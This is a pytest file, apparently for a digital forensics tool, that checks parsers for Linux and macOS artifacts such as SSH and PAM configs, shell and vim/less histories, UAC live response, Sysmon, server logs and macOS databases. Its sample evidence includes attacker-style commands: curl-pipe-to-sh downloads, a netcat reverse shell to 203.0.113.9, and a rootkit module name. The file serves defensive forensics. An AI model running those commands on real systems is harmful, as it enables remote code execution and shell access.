"""The Linux and macOS formats of Phase F12 (design spec 6.1.1): SSH client and server files, PAM, init
scripts and other autostarts, host identity, vim and less histories, the shells of databases, faillog,
the whole of UAC's live response, Sysmon for Linux, database and web server logs, container and
Kubernetes audit logs; on macOS KnowledgeC, QuarantineEventsV2, TCC, the install history and log,
preferences and background items, FSEvents and the unified log as log show writes it."""
import gzip
import plistlib
import sqlite3
import struct
from contextlib import closing

import orjson
import pytest

from casestrata.core import connect, expect, normalize
from casestrata.core.parsers import ParseContext, registry
from casestrata.core.parsers import linux as lx
from casestrata.core.parsers import linux_logs as ll
from casestrata.core.parsers import linux_more as lm
from casestrata.core.parsers import macos as mac
from query_case import Case, reader, rec
from test_core_browsers import parse, src
from test_core_windows import issues, records

NORM = normalize.default()


def typed(fields, artifact):
    got = NORM.apply(fields, artifact)
    return got, NORM.evidence_of(got.event_type)


def chosen(data: bytes, lineage: str) -> str:
    name = lineage.rsplit("/", 1)[-1]
    return registry.choose(data[:4096], name, lineage=lineage).parser.name


def rows(parser, data: bytes, lineage: str) -> list:
    return records(parse(parser, data, lineage))


ROOT = "root:u/[root]"


# --- configuration files ---------------------------------------------------------------------------

def test_known_hosts_are_ssh_connections_made_from_the_host():
    data = (b"web01.corp.example,10.0.0.7 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl\n"
            b"[203.0.113.9]:2222 ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTY=\n"
            b"|1|F1E1KeoE/eEWhi10WpGv4OdiO6Y=|3988QV0VE8wmZL7suNrYQLITLCg= ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ==\n")
    lineage = f"{ROOT}/home/bob/.ssh/known_hosts"
    assert chosen(data, lineage) == "linux_config"
    plain, port, hashed = rows(lm.LinuxConfigParser(), data, lineage)
    got, kind = typed(plain.fields, "linux_config")
    assert (got.event_type, kind, got.columns["domain"], got.columns["dst_ip"], got.columns["actor_account"]) == \
        ("ssh_known_host", "network", "web01.corp.example", "10.0.0.7", "bob")
    assert got.times == ()                                     # untimed: the file keeps no time
    got, _ = typed(port.fields, "linux_config")
    assert (got.columns["dst_ip"], got.columns["dst_port"], got.columns.get("domain")) == ("203.0.113.9", 2222, None)
    got, _ = typed(hashed.fields, "linux_config")
    assert (got.attrs["hashed_host"], got.columns.get("domain")) == ("true", None)


def test_ssh_client_and_server_options_keep_their_block():
    client = b"Host jump\n  HostName 203.0.113.9\n  ProxyCommand ssh -W %h:%p evil\nHost *\n  ForwardAgent=yes\n"
    lineage = f"{ROOT}/home/bob/.ssh/config"
    found = rows(lm.LinuxConfigParser(), client, lineage)
    proxy = [r for r in found if r.fields.get("option") == "ProxyCommand"][0]
    got, kind = typed(proxy.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["option_block"], got.attrs["option_value"]) == \
        ("ssh_client_option", "configuration", "Host jump", "ssh -W %h:%p evil")
    forward = [r for r in found if r.fields.get("option") == "ForwardAgent"][0]
    assert (forward.fields["value"], forward.fields["block"]) == ("yes", "Host *")
    # the block is in the lines before: a line read again alone says nothing new
    assert lm.LinuxConfigParser().fields_of(proxy.raw, ParseContext(lineage, "config", {})) is None
    server = b"PermitRootLogin yes\nMatch User backup\n  ForceCommand /tmp/x\n"
    first, match, force = rows(lm.LinuxConfigParser(), server, f"{ROOT}/etc/ssh/sshd_config")
    got, kind = typed(first.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["option_name"], got.attrs["option_value"]) == \
        ("sshd_option", "configuration", "permitrootlogin", "yes")   # keywords: sshd reads them in any case
    assert typed(force.fields, "linux_config")[0].attrs["option_block"] == "Match User backup"


def test_pam_rules_name_their_module_and_control():
    data = (b"auth [success=1 default=ignore] pam_unix.so nullok\n@include common-account\n"
            b"-session optional pam_exec.so /tmp/.x/hook.sh\n")
    lineage = f"{ROOT}/etc/pam.d/sshd"
    assert chosen(data, lineage) == "linux_config"
    unix, include, hook = rows(lm.LinuxConfigParser(), data, lineage)
    got, kind = typed(unix.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["pam_control"], got.attrs["module_name"], got.attrs["service_name"]) == \
        ("pam_module", "configuration", "[success=1 default=ignore]", "pam_unix.so", "sshd")
    assert include.fields["kind"] == "pam_include"
    got, _ = typed(hook.fields, "linux_config")
    assert (got.attrs["pam_type"], got.attrs["module_name"], got.attrs["module_args"]) == \
        ("session", "pam_exec.so", "/tmp/.x/hook.sh")


@pytest.mark.parametrize("path, data, name, command", [
    ("etc/init.d/evil", b"#!/bin/sh\n### BEGIN INIT INFO\n# Provides: evil\n# Short-Description: updater\n"
     b"### END INIT INFO\nDAEMON=/usr/local/bin/.evil\nstart-stop-daemon --start --exec $DAEMON\n", "evil", "/usr/local/bin/.evil"),
    ("etc/rc3.d/S99evil", b"#!/bin/sh\n# description: x\n/tmp/x &\n", "S99evil", None),
    ("etc/xdg/autostart/updater.desktop", b"[Desktop Entry]\nType=Application\nName=Updater\nExec=/home/bob/.u/run\n",
     "Updater", "/home/bob/.u/run"),
    ("etc/update-motd.d/99-evil", b"#!/bin/sh\n# say hi\ncurl -s http://203.0.113.9/x | sh\n", "99-evil",
     "curl -s http://203.0.113.9/x | sh"),
])
def test_init_scripts_autostart_entries_and_motd_scripts_are_autoruns(path, data, name, command):
    lineage = f"{ROOT}/{path}"
    assert chosen(data, lineage) == "linux_config"
    (one,) = rows(lm.LinuxConfigParser(), data, lineage)
    got, kind = typed(one.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["autorun_name"], got.columns.get("command_line")) == \
        ("autorun_configured", "configuration", name, command)
    assert lm.LinuxConfigParser().fields_of(one.raw, ParseContext(lineage, path.rsplit("/", 1)[-1], {})) == one.fields


def test_modules_load_and_host_identity():
    (module,) = rows(lm.LinuxConfigParser(), b"# rootkit\ndiamorphine\n", f"{ROOT}/etc/modules-load.d/x.conf")[1:]
    got, kind = typed(module.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["module_name"]) == ("autorun_configured", "configuration", "diamorphine")
    (host,) = rows(lm.LinuxConfigParser(), b"web01\n", f"{ROOT}/etc/hostname")
    assert typed(host.fields, "linux_config")[0].attrs["workstation"] == "web01"
    (release,) = rows(lm.LinuxConfigParser(), b'NAME="Ubuntu"\nVERSION_ID="22.04"\nPRETTY_NAME="Ubuntu 22.04.3 LTS"\nID=ubuntu\n',
                      f"{ROOT}/etc/os-release")
    got, kind = typed(release.fields, "linux_config")
    assert (got.event_type, kind, got.attrs["product"], got.attrs["os_build"]) == \
        ("host_identity", "configuration", "Ubuntu 22.04.3 LTS", "22.04")


# --- histories ------------------------------------------------------------------------------------------

def test_the_histories_of_database_and_python_shells_are_commands():
    (one,) = rows(lm.ShellHistoryParser(), b"select\\040*\\040from\\040users;\n", f"{ROOT}/root/.mysql_history")
    got, kind = typed(one.fields, "shell_history")
    assert (got.event_type, kind, got.columns["command_line"], got.attrs["program"]) == \
        ("shell_command", "execution", "select * from users;", "mysql")
    (py,) = rows(lm.ShellHistoryParser(), b"import os; os.system('id')\n", f"{ROOT}/home/bob/.python_history")
    assert py.fields["shell"] == "python" and py.fields["user"] == "bob"


VIMINFO = (b"# This viminfo file was generated by Vim 8.2.\n|1,4\n*encoding=utf-8\n\n"
           b"# Command Line History (newest to oldest):\n:!wget http://203.0.113.9/x.sh\n|2,0,1666430500,,\"!wget http://203.0.113.9/x.sh\"\n"
           b":wq\n|2,0,1666430400,,\"wq\"\n\n# Search String History (newest to oldest):\n?/password\n|2,1,1666430300,47,\"password\"\n\n"
           b"# History of marks within files (newest to oldest):\n\n> ~/.ssh/authorized_keys\n\t*\t1666430600\t0\n\t\"\t1\t0\n")


def test_viminfo_gives_the_files_opened_and_the_shell_commands_run_from_vim():
    lineage = f"{ROOT}/root/.viminfo"
    assert chosen(VIMINFO, lineage) == "editor_history"
    found = rows(lm.EditorHistoryParser(), VIMINFO, lineage)
    assert [r.fields["kind"] for r in found] == ["shell_escape", "editor_command", "search", "file"]
    got, kind = typed(found[0].fields, "editor_history")
    assert (got.event_type, kind, got.columns["command_line"], got.columns["actor_account"]) == \
        ("shell_command", "execution", "wget http://203.0.113.9/x.sh", "root")
    assert got.times[0].raw == 1666430500
    assert typed(found[1].fields, "editor_history")[0].event_type is None       # :wq ran nothing
    got, kind = typed(found[3].fields, "editor_history")
    assert (got.event_type, kind, got.columns["file_path"], got.times[0].raw) == \
        ("recently_used", "access", "~/.ssh/authorized_keys", 1666430600)
    again = lm.EditorHistoryParser().fields_of(found[0].raw, ParseContext(lineage, ".viminfo", {}))
    assert again == found[0].fields


def test_lesshst_shell_escapes():
    data = b'.less-history-file:\n.search\n"password\n.shell\n"!nc -e /bin/sh 203.0.113.9 4444\n'
    search, shell = rows(lm.EditorHistoryParser(), data, f"{ROOT}/home/bob/.lesshst")
    assert typed(search.fields, "editor_history")[0].event_type is None
    got, kind = typed(shell.fields, "editor_history")
    assert (got.event_type, kind, got.columns["command_line"]) == ("shell_command", "execution", "nc -e /bin/sh 203.0.113.9 4444")


def test_faillog_counts_the_failed_logins_of_a_user():
    data = bytes(32 * 1000) + struct.pack("<hh12sqq", 3, 0, b"ssh:notty", 1666430400, 0)
    lineage = f"{ROOT}/var/log/faillog"
    assert chosen(data, lineage) == "faillog"
    (one,) = rows(lm.FaillogParser(), data, lineage)
    got, kind = typed(one.fields, "faillog")
    assert (got.event_type, kind, got.attrs["uid"], got.attrs["failed_logons"], got.times[0].raw) == \
        ("failed_logon_count", "logon", 1000, 3, 1666430400)


# --- UAC live response -------------------------------------------------------------------------------------

LIVE = "root:u/uac-web01-linux-20221022101112/live_response"


@pytest.mark.parametrize("name, data, event_type, check", [
    ("system/lsmod.txt", b"Module                  Size  Used by\ndiamorphine            16384  0\n", "module_listed",
     {"module_name": "diamorphine"}),
    ("system/mount.txt", b"/dev/sda1 on / type ext4 (rw,relatime)\n", "mount_listed", {"mount_point": "/", "fs_type": "ext4"}),
    ("packages/dpkg_-l.txt", b"Desired=Unknown/Install/Remove/Purge/Hold\n||/ Name Version Architecture Description\n"
     b"+++-====-====-====-====\nii  openssh-server  1:8.9p1-3  amd64  secure shell server\n", "package_listed",
     {"package": "openssh-server", "package_version": "1:8.9p1-3"}),
    ("packages/rpm_-qa.txt", b"openssh-server-8.0p1-10.el8.x86_64\n", "package_listed",
     {"package": "openssh-server", "package_arch": "x86_64"}),
    ("network/ip_route.txt", b"default via 10.0.0.1 dev eth0 proto dhcp metric 100\n", "route_listed",
     {"route_destination": "default", "route_gateway": "10.0.0.1"}),
    ("network/iptables-save.txt", b"*filter\n:INPUT ACCEPT [0:0]\n-A INPUT -s 203.0.113.9/32 -j ACCEPT\nCOMMIT\n",
     "firewall_rule_listed", {"firewall_table": "filter", "firewall_chain": "INPUT"}),
])
def test_the_live_response_is_the_state_at_collection_time(name, data, event_type, check):
    lineage = f"{LIVE}/{name}"
    found = [r for r in rows(lm.UacLiveParser(), data, lineage) if r.fields["kind"] not in ("line",)]
    got, kind = typed(found[0].fields, "uac_live")
    assert (got.event_type, kind) == (event_type, "collection_state")
    assert {k: got.attrs[k] for k in check} == check
    assert got.times[0].raw == "2022-10-22T10:11:12"               # UAC's output name
    assert got.host == "web01"


def test_ip_addr_neighbours_containers_and_crontab():
    found = rows(lm.UacLiveParser(), b"2: eth0: <BROADCAST,UP> mtu 1500\n    link/ether 00:11:22:33:44:55 brd ff:ff:ff:ff:ff:ff\n"
                                     b"    inet 10.0.0.5/24 brd 10.0.0.255 scope global eth0\n", f"{LIVE}/network/ip_addr_show.txt")
    typed_ = [typed(r.fields, "uac_live")[0] for r in found if r.fields["kind"] == "interface"]
    assert [(g.attrs.get("mac_address"), g.attrs.get("interface_ip")) for g in typed_] == \
        [("00:11:22:33:44:55", None), (None, "10.0.0.5")]
    (neigh,) = rows(lm.UacLiveParser(), b"10.0.0.1 dev eth0 lladdr 00:aa:bb:cc:dd:ee REACHABLE\n", f"{LIVE}/network/ip_neigh.txt")
    assert typed(neigh.fields, "uac_live")[0].columns["dst_ip"] == "10.0.0.1"
    (arp,) = rows(lm.UacLiveParser(), b"? (10.0.0.9) at 00:aa:bb:cc:dd:ff [ether] on eth0\n", f"{LIVE}/network/arp_-a.txt")
    assert arp.fields["kind"] == "neighbor" and arp.fields["mac"] == "00:aa:bb:cc:dd:ff"
    ps = (b"CONTAINER ID   IMAGE          COMMAND                  CREATED       STATUS       PORTS     NAMES\n"
          b"0a1b2c3d4e5f   alpine:3.18    \"/bin/sh -c 'nc -l'\"     2 hours ago   Up 2 hours             miner\n")
    container = [r for r in rows(lm.UacLiveParser(), ps, f"{LIVE}/containers/docker_ps_-a.txt") if r.fields["kind"] == "container"]
    got, _ = typed(container[0].fields, "uac_live")
    assert (got.event_type, got.attrs["container_name"], got.attrs["container_image"], got.attrs["status"]) == \
        ("container_listed", "miner", "alpine:3.18", "up 2 hours")
    (cron,) = rows(lm.UacLiveParser(), b"*/5 * * * * curl -s http://203.0.113.9/m | sh\n", f"{LIVE}/system/crontab_-l_-u_root.txt")
    got, kind = typed(cron.fields, "uac_live")
    assert (got.event_type, kind, got.columns["actor_account"], got.columns["command_line"]) == \
        ("task_registered", "configuration", "root", "curl -s http://203.0.113.9/m | sh")


def test_a_row_read_by_its_header_is_not_read_again_without_it():
    lineage = f"{LIVE}/process/ps_-ef.txt"
    data = b"UID PID PPID C STIME TTY TIME CMD\nroot 4242 1 0 10:00 ? 00:00:00 /tmp/.x/miner\n"
    (row,) = rows(lm.UacLiveParser(), data, lineage)
    assert row.fields["kind"] == "process"
    assert lm.UacLiveParser().fields_of(row.raw, ParseContext(lineage, "ps_-ef.txt", {})) is None


# --- logs --------------------------------------------------------------------------------------------------

SYSMON = ('Oct 22 10:11:12 web01 sysmon: <Event><System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/>'
          '<EventID>1</EventID><Version>5</Version><Level>4</Level><Task>1</Task><Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>'
          '<TimeCreated SystemTime="2022-10-22T10:11:12.345678000Z"/><EventRecordID>12</EventRecordID><Correlation/>'
          '<Execution ProcessID="1234" ThreadID="1234"/><Channel>Linux-Sysmon/Operational</Channel><Computer>web01</Computer>'
          '<Security UserId="0"/></System><EventData><Data Name="RuleName">-</Data><Data Name="ProcessId">4242</Data>'
          '<Data Name="Image">/usr/bin/curl</Data><Data Name="CommandLine">curl http://203.0.113.9/x</Data>'
          '<Data Name="User">root</Data><Data Name="ParentProcessId">4000</Data><Data Name="ParentImage">/bin/bash</Data>'
          '</EventData></Event>')


def test_sysmon_for_linux_in_syslog_is_read_like_sysmon_on_windows():
    (line,) = rows(lx.SyslogParser(), SYSMON.encode() + b"\n", f"{ROOT}/var/log/syslog")
    assert line.fields["event"] == "sysmon_1"
    got, kind = typed(line.fields, "syslog")
    assert (got.event_type, kind, got.columns["process_name"], got.columns["command_line"], got.columns["actor_account"]) == \
        ("process_start", "execution", "curl", "curl http://203.0.113.9/x", "root")
    assert got.times[0].raw == "2022-10-22T10:11:12.345678000Z"
    refused = SYSMON.replace("<Event>", '<!DOCTYPE x [<!ENTITY a "b">]><Event>', 1)
    (plain,) = rows(lx.SyslogParser(), refused.encode() + b"\n", f"{ROOT}/var/log/syslog")
    assert "Event" not in plain.fields and plain.fields["event"] == "sysmon"


def test_ufw_log_is_read_as_syslog():
    data = (b"Oct 22 10:11:12 web01 kernel: [1234.5] [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.9 DST=10.0.0.5 "
            b"PROTO=TCP SPT=51514 DPT=22\n")
    assert chosen(data, f"{ROOT}/var/log/ufw.log") == "syslog"


def test_database_logins_failures_connections_and_queries():
    mysql = (b"2022-10-22T10:11:12.123456Z 8 [Note] [MY-010926] [Server] Access denied for user 'root'@'203.0.113.9' (using password: YES)\n"
             b"2022-10-22T10:11:13.000000Z\t   9 Connect\tapp@10.0.0.7 on shop using TCP/IP\n"
             b"2022-10-22T10:11:14.000000Z\t   9 Query\tSELECT * FROM users\n")
    lineage = f"{ROOT}/var/log/mysql/error.log"
    assert chosen(mysql, lineage) == "db_server_log"
    denied, connect_, query = rows(ll.DbServerLogParser(), mysql, lineage)
    got, kind = typed(denied.fields, "db_server_log")
    assert (got.event_type, kind, got.columns["outcome"], got.columns["src_ip"], got.columns["target_account"]) == \
        ("logon", "logon", "failure", "203.0.113.9", "root")
    assert got.times[0].raw == "2022-10-22T10:11:12.123456Z"
    got, kind = typed(connect_.fields, "db_server_log")
    assert (got.event_type, kind, got.columns.get("outcome"), got.attrs["object_name"]) == ("db_connect", "logon", None, "shop")
    got, kind = typed(query.fields, "db_server_log")
    assert (got.event_type, kind, got.attrs["statement"]) == ("db_query", "access", "SELECT * FROM users")
    pg = (b"2022-10-22 10:11:12.345 UTC [1234] postgres@shop LOG:  connection authorized: user=postgres database=shop\n"
          b'2022-10-22 10:11:13.000 UTC [1235] FATAL:  password authentication failed for user "admin"\n'
          b'2022-10-22 10:11:14.000 KST [1236] FATAL:  no pg_hba.conf entry for host "203.0.113.9", user "x", database "y"\n')
    lineage = f"{ROOT}/var/log/postgresql/postgresql-14-main.log"
    assert chosen(pg, lineage) == "db_server_log"
    ok, failed, hba = rows(ll.DbServerLogParser(), pg, lineage)
    got, _ = typed(ok.fields, "db_server_log")
    assert (got.columns["outcome"], got.columns["target_account"], got.times[0].raw) == ("success", "postgres",
                                                                                       "2022-10-22T10:11:12.345Z")
    assert typed(failed.fields, "db_server_log")[0].columns["target_account"] == "admin"
    got, _ = typed(hba.fields, "db_server_log")
    assert (got.columns["src_ip"], got.attrs["time_zone"], got.times[0].raw) == ("203.0.113.9", "KST", "2022-10-22T10:11:14.000")


def test_web_server_error_logs():
    nginx = (b'2022/10/22 10:11:12 [error] 1234#1234: *5 open() "/var/www/html/shell.php" failed (2: No such file or directory), '
             b'client: 203.0.113.9, server: _, request: "GET /shell.php HTTP/1.1", host: "web01.corp.example"\n'
             b"2022/10/22 10:00:00 [notice] 1#1: signal process started\n")
    lineage = f"{ROOT}/var/log/nginx/error.log"
    assert chosen(nginx, lineage) == "web_error"
    client, server = rows(ll.WebErrorParser(), nginx, lineage)
    got, kind = typed(client.fields, "web_error")
    assert (got.event_type, kind, got.columns["src_ip"], got.attrs["url"], got.columns["domain"]) == \
        ("web_server_error", "network", "203.0.113.9", "/shell.php", "web01.corp.example")
    assert got.times[0].raw == "2022-10-22T10:11:12"
    assert typed(server.fields, "web_error")[0].event_type is None
    apache = (b"[Sat Oct 22 10:11:12.345678 2022] [php7:error] [pid 1234] [client 203.0.113.9:51514] PHP Fatal error: x in "
              b"/var/www/html/up.php on line 3\n")
    (one,) = rows(ll.WebErrorParser(), apache, f"{ROOT}/var/log/apache2/error.log")
    got, _ = typed(one.fields, "web_error")
    assert (got.columns["src_ip"], got.columns["src_port"], got.attrs["severity"], got.times[0].raw) == \
        ("203.0.113.9", 51514, "error", "2022-10-22T10:11:12.345678")


def test_container_logs_and_the_kubernetes_audit_log():
    lineage = f"{ROOT}/var/log/pods/prod_web-7d4_0b1c/nginx/0.log"
    data = b"2022-10-22T10:11:12.345678901Z stdout F GET /shell.php 200\n"
    assert chosen(data, lineage) == "cri_log"
    (one,) = rows(ll.CriLogParser(), data, lineage)
    got, kind = typed(one.fields, "container_log")
    assert (got.event_type, kind, got.attrs["k8s_namespace"], got.attrs["pod_name"], got.attrs["container_name"]) == \
        ("container_output", "other", "prod", "web-7d4", "nginx")
    def event(stage, verb, resource, sub=None):
        ref = {"resource": resource, "namespace": "prod", "name": "web-7d4"}
        if sub:
            ref["subresource"] = sub
        return orjson.dumps({"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": "a1", "stage": stage, "verb": verb,
                             "user": {"username": "system:serviceaccount:prod:default"}, "sourceIPs": ["203.0.113.9"],
                             "objectRef": ref, "responseStatus": {"code": 201},
                             "requestReceivedTimestamp": "2022-10-22T10:11:12.000000Z"})
    data = b"\n".join([event("RequestReceived", "create", "pods", "exec"), event("ResponseComplete", "create", "pods", "exec"),
                       event("ResponseComplete", "create", "secrets"), event("ResponseComplete", "list", "secrets")]) + b"\n"
    assert chosen(data, f"{ROOT}/var/log/kube-apiserver/audit.log") == "k8s_audit"
    received, exec_, change, read = [typed(r.fields, "k8s_audit") for r in rows(ll.K8sAuditParser(), data, "root:u/audit.log")]
    assert received[0].event_type is None and read[0].event_type is None
    assert (exec_[0].event_type, exec_[1], exec_[0].attrs["k8s_subresource"]) == ("container_exec", "execution", "exec")
    assert (change[0].event_type, change[1], change[0].columns["src_ip"], change[0].attrs["status"]) == \
        ("cluster_api_call", "change", "203.0.113.9", "201")


# --- macOS ---------------------------------------------------------------------------------------------------

def sqlite_bytes(tmp_path, name, script):
    path = tmp_path / name
    with closing(sqlite3.connect(path)) as conn:
        conn.executescript(script)
    return path.read_bytes()


MAC = "root:u/[root]"


def test_knowledgec_app_usage_is_execution(tmp_path):
    data = sqlite_bytes(tmp_path, "knowledgeC.db",
                        "CREATE TABLE ZSOURCE (Z_PK INTEGER, ZBUNDLEID TEXT);"
                        "CREATE TABLE ZOBJECT (Z_PK INTEGER, ZSTREAMNAME TEXT, ZVALUESTRING TEXT, ZSTARTDATE REAL, ZENDDATE REAL,"
                        " ZCREATIONDATE REAL, ZSECONDSFROMGMT INTEGER, ZSOURCE INTEGER);"
                        "INSERT INTO ZSOURCE VALUES (1, 'com.apple.Terminal');"
                        "INSERT INTO ZOBJECT VALUES (1, '/app/inFocus', 'com.apple.Terminal', 688123872.0, 688123932.0, 688123932.5, 32400, 1);"
                        "INSERT INTO ZOBJECT VALUES (2, '/device/isLocked', NULL, 688123000.0, 688123100.0, NULL, 32400, NULL);")
    lineage = f"{MAC}/Users/bob/Library/Application Support/Knowledge/knowledgeC.db"
    assert chosen(data, lineage) == "macos_knowledgec"
    app, locked = rows(mac.KnowledgeCParser(), data, lineage)
    got, kind = typed(app.fields, "knowledgec")
    assert (got.event_type, kind, got.attrs["program"], got.columns["actor_account"]) == \
        ("app_in_focus", "execution", "com.apple.terminal", "bob")
    assert [t.raw for t in got.times] == [(688123872 + mac.COCOA) * 1_000_000, (688123932 + mac.COCOA) * 1_000_000]
    assert typed(locked.fields, "knowledgec")[0].event_type is None


def test_quarantine_events_are_downloads_and_tcc_is_permissions(tmp_path):
    data = sqlite_bytes(tmp_path, "com.apple.LaunchServices.QuarantineEventsV2",
                        "CREATE TABLE LSQuarantineEvent (LSQuarantineEventIdentifier TEXT, LSQuarantineTimeStamp REAL,"
                        " LSQuarantineAgentBundleIdentifier TEXT, LSQuarantineAgentName TEXT, LSQuarantineDataURLString TEXT,"
                        " LSQuarantineSenderName TEXT, LSQuarantineOriginURLString TEXT);"
                        "INSERT INTO LSQuarantineEvent VALUES ('E1', 688123872.0, 'com.google.Chrome', 'Google Chrome',"
                        " 'https://dl.evil.example/Update.dmg', NULL, 'https://evil.example/');")
    lineage = f"{MAC}/Users/bob/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2"
    assert chosen(data, lineage) == "macos_quarantine"
    (one,) = rows(mac.QuarantineParser(), data, lineage)
    got, kind = typed(one.fields, "quarantine")
    assert (got.event_type, kind, got.columns["domain"], got.attrs["url"], got.attrs["program"]) == \
        ("file_downloaded", "network", "dl.evil.example", "https://dl.evil.example/Update.dmg", "google chrome")
    tcc = sqlite_bytes(tmp_path, "TCC.db", "CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER,"
                       " auth_reason INTEGER, last_modified INTEGER);"
                       "INSERT INTO access VALUES ('kTCCServiceSystemPolicyAllFiles', '/tmp/.x/agent', 1, 2, 4, 1666430400);")
    lineage = f"{MAC}/Library/Application Support/com.apple.TCC/TCC.db"
    assert chosen(tcc, lineage) == "macos_tcc"
    (one,) = rows(mac.TccParser(), tcc, lineage)
    got, kind = typed(one.fields, "tcc")
    assert (got.event_type, kind, got.attrs["tcc_service"], got.attrs["status"], got.times[0].raw) == \
        ("privacy_permission_set", "configuration", "ktccservicesystempolicyallfiles", "allowed", 1666430400)
    old = sqlite_bytes(tmp_path, "old.db", "CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, allowed INTEGER);"
                       "INSERT INTO access VALUES ('kTCCServiceCamera', 'com.evil', 0, 1);")
    (one,) = rows(mac.TccParser(), old, lineage)
    assert one.fields["auth"] == "allowed"


def test_install_history_and_install_log():
    from datetime import datetime
    data = plistlib.dumps([{"date": datetime(2022, 10, 22, 1, 11, 12), "displayName": "Evil Helper", "displayVersion": "1.0",
                            "packageIdentifiers": ["com.evil.helper"], "processName": "installer"}])
    lineage = f"{MAC}/Library/Receipts/InstallHistory.plist"
    assert chosen(data, lineage) == "macos_install_history"
    (one,) = rows(mac.InstallHistoryParser(), data, lineage)
    got, kind = typed(one.fields, "macos_installs")
    assert (got.event_type, kind, got.attrs["package"], got.times[0].raw) == \
        ("package_changed", "configuration", "evil helper", "2022-10-22T01:11:12Z")
    log = b'2022-10-22 10:11:12+09 MacBook installd[456]: PackageKit: Installed "Evil Helper" (1.0)\n'
    lineage = f"{MAC}/private/var/log/install.log"
    assert chosen(log, lineage) == "macos_install_log"
    (one,) = rows(mac.InstallLogParser(), log, lineage)
    got, kind = typed(one.fields, "macos_install_log")
    assert (got.event_type, got.attrs["package_version"], got.times[0].raw, got.host) == \
        ("package_changed", "1.0", "2022-10-22T10:11:12+09:00", "macbook")


def test_preferences_login_items_recent_items_and_background_items():
    login = plistlib.dumps({"SessionItems": {"CustomListItems": [{"Name": "Updater", "Alias": b"\x00\x01"}]}})
    lineage = f"{MAC}/Users/bob/Library/Preferences/com.apple.loginitems.plist"
    assert chosen(login, lineage) == "macos_plist"
    (one,) = rows(mac.MacPlistParser(), login, lineage)
    got, kind = typed(one.fields, "macos_plist")
    assert (got.event_type, kind, got.attrs["autorun_name"], got.columns["actor_account"]) == \
        ("autorun_configured", "configuration", "Updater", "bob")
    recent = plistlib.dumps({"RecentServers": {"CustomListItems": [{"Name": "smb://10.0.0.7/share"}]}})
    (one,) = rows(mac.MacPlistParser(), recent, f"{MAC}/Users/bob/Library/Preferences/com.apple.recentitems.plist")
    got, kind = typed(one.fields, "macos_plist")
    assert (got.event_type, kind, got.attrs["object_name"], got.attrs["list_name"]) == \
        ("recently_used", "access", "smb://10.0.0.7/share", "recentservers")
    # a preference file no kind reads (the login window's is read since version 2: test_core_typed_records.py)
    other = plistlib.dumps({"autohide": True, "orientation": "left"})
    found = rows(mac.MacPlistParser(), other, f"{MAC}/Users/bob/Library/Preferences/com.apple.dock.plist")
    assert sorted((r.fields["key"], r.fields["value"]) for r in found) == [("autohide", "true"), ("orientation", "left")]
    assert typed(found[0].fields, "macos_plist")[0].event_type is None
    btm = plistlib.dumps({"$archiver": "NSKeyedArchiver", "$version": 100000, "$top": {"root": plistlib.UID(1)},
                          "$objects": ["$null", "/Applications/Evil.app", "com.evil.agent", "NSMutableArray",
                                       "file:///Users/bob/Library/LaunchAgents/com.evil.agent.plist", plistlib.UID(1)]},
                         fmt=plistlib.FMT_BINARY)
    lineage = f"{MAC}/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v8.btm"
    assert chosen(btm, lineage) == "macos_plist"
    found = parse(mac.MacPlistParser(), btm, lineage)
    assert ("partial_interpretation", "info", 0) in issues(found)
    assert [r.fields["item"] for r in records(found)] == ["/Applications/Evil.app", "com.evil.agent",
                                                         "file:///Users/bob/Library/LaunchAgents/com.evil.agent.plist"]


def fsevents(records_, magic=b"2SLD"):
    body = b""
    for path, event_id, flags, node in records_:
        body += path + b"\x00" + struct.pack("<QI", event_id, flags)
        if magic != b"1SLD":
            body += struct.pack("<Q", node)
        if magic == b"3SLD":
            body += b"\x00" * 4
    return gzip.compress(magic + b"\x00" * 4 + struct.pack("<I", 12 + len(body)) + body)


def test_fsevents_records_are_changes_and_deletions_without_time():
    data = fsevents([(b"Users/bob/Downloads/Update.dmg", 100, 0x01000000 | 0x00008000, 7),
                     (b"Users/bob/Downloads/Update.dmg", 101, 0x02000000 | 0x00008000, 7)])
    lineage = f"{MAC}/.fseventsd/0000000000a1b2c3"
    assert chosen(data, lineage) == "macos_fsevents"
    created, removed = rows(mac.FseventsParser(), data, lineage)
    got, kind = typed(created.fields, "fsevents")
    assert (got.event_type, kind, got.columns["file_path"], got.attrs["fs_flags"], got.times) == \
        ("fs_event_recorded", "change", "/Users/bob/Downloads/Update.dmg", "FileEvent;Created", ())
    got, kind = typed(removed.fields, "fsevents")
    assert (got.event_type, kind, got.attrs["fs_event_id"], got.attrs["inode"]) == ("file_deleted", "deletion", 101, 7)
    assert mac.FseventsParser().fields_of(removed.raw, ParseContext(lineage, "x", {})) == removed.fields
    (v3,) = rows(mac.FseventsParser(), fsevents([(b"private/tmp/x", 5, 0x10000000, 9)], b"3SLD"), lineage)
    assert (v3.fields["kind"], v3.fields["node_id"], v3.fields["version"]) == ("modified", 9, "3SLD")


def test_the_unified_log_as_log_show_writes_it():
    line = orjson.dumps({"timestamp": "2022-10-22 10:11:12.345678+0900", "eventMessage": "Accepted publickey for bob from 203.0.113.9 port 51514 ssh2",
                         "processImagePath": "/usr/sbin/sshd", "processID": 4242, "subsystem": "", "category": "",
                         "messageType": "Default", "eventType": "logEvent"})
    lineage = f"{MAC}/live_response/system/log_show_--style_ndjson.txt"
    assert chosen(line + b"\n", "root:u/out/log_show.ndjson") == "macos_unified_log_json"
    (one,) = rows(mac.UnifiedLogJsonParser(), line + b"\n", lineage)
    got, kind = typed(one.fields, "macos_unified_log")
